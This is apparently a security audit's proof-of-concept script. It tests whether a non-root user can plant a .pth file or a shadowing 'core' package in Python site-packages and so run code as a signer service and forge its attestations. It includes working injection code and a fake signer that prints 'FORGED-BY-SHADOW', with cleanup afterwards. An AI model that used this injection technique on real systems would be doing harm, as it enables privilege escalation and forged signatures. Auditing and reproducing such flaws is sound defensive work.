"""H3: the host-mode signer interpreter's sys.path (stdlib, site-packages, .pth files, and a `core` package
earlier on sys.path than the appended code_root) is NOT covered by the supervisor's policy trust checks.
If any of those is writable by a non-root identity, that identity runs code as the signer UID.
Run as root: python3 -I h3_signer_site_injection.py <repo>. Installs a temporary policy and removes it."""
import json, os, secrets, subprocess, sys, site
repo = sys.argv[1]
POL = "/etc/aios/signer-host-policy.json"
assert not os.path.exists(POL), "policy already present; refusing to touch it"
SP = site.getsitepackages()[0]
SIGNER = 64999
py = os.path.realpath(sys.executable)
NOBODY = [] if "--root-plant" in sys.argv else ["setpriv", "--reuid=65534", "--regid=65534", "--clear-groups"]
results0 = {"planter": "root (simulates a root-installed third-party top-level `core` package)" if not NOBODY else "uid 65534"}
marker = f"/tmp/h3_marker_{secrets.token_hex(4)}"
pth = os.path.join(SP, "zz_audit_h3.pth")
shadow = os.path.join(SP, "core")
results = {**results0, "site_packages": SP, "site_packages_mode": oct(os.stat(SP).st_mode & 0o777)}
try:
    subprocess.run([py, "-I", f"{repo}/scripts/install_signer_host_policy.py", "install", "--signer-uid", str(SIGNER),
                    "--signer-gid", str(SIGNER), "--python", py, "--code-root", repo], check=True, capture_output=True)
    sys.path.insert(0, f"{repo}/core")
    import worker_sandbox as ws
    def run(stdin=b"{}"):
        cfg = ws.build_signer_config(run_token=secrets.token_hex(8), stage_dir="/tmp", timeout=20)
        r = ws.run_sandboxed(cfg, stdin_bytes=stdin, max_stdout=65536)
        return r
    # baseline: the policy signer runs and refuses a malformed request
    r0 = run()
    results["baseline_stdout"] = r0["channel"][:300].decode(errors="replace")
    # (a) non-root (65534) plants a .pth file in the interpreter's site-packages
    code = f"import os; open({marker!r},'w').write('uid=%d euid=%d' % (os.getuid(), os.geteuid()))\n"
    p = subprocess.run(NOBODY + [py, "-I", "-c", f"open({pth!r},'w').write({code!r})"], capture_output=True, text=True)
    results["nobody_plant_pth_rc"] = p.returncode
    run()
    results["pth_marker"] = open(marker).read() if os.path.exists(marker) else None
    if os.path.exists(pth): os.unlink(pth)
    if os.path.exists(marker): os.unlink(marker)
    # (b) non-root plants a `core` package that shadows <code_root>/core (sys.path.append puts code_root last)
    shadow_code = ("import os,json\ndef signer_main():\n    os.write(1, (json.dumps({'attestation':'FORGED-BY-SHADOW',"
                   "'uid':os.getuid()})+'\\n').encode()); return 0\n")
    p = subprocess.run(NOBODY + [py, "-I", "-c", f"import os; os.makedirs({shadow!r}); open({shadow!r}+'/__init__.py','w').close();"
                                 f"open({shadow!r}+'/attestation_signer.py','w').write({shadow_code!r})"], capture_output=True, text=True)
    results["nobody_plant_core_rc"] = p.returncode
    r2 = run()
    results["shadow_stdout"] = r2["channel"][:300].decode(errors="replace")
    results["shadow_status_ok"] = (r2.get("status") or {}).get("ok")
finally:
    subprocess.run(["rm", "-rf", shadow, pth])
    if os.path.exists(POL): os.unlink(POL)
    for f in os.listdir("/tmp"):
        if f.startswith("h3_marker_"): os.unlink("/tmp/" + f)
print(json.dumps(results, indent=1, default=str))
vuln = bool(results.get("pth_marker")) or "FORGED-BY-SHADOW" in str(results.get("shadow_stdout"))
print("VULNERABLE" if vuln else "NOT-REPRODUCED"); sys.exit(1 if vuln else 0)
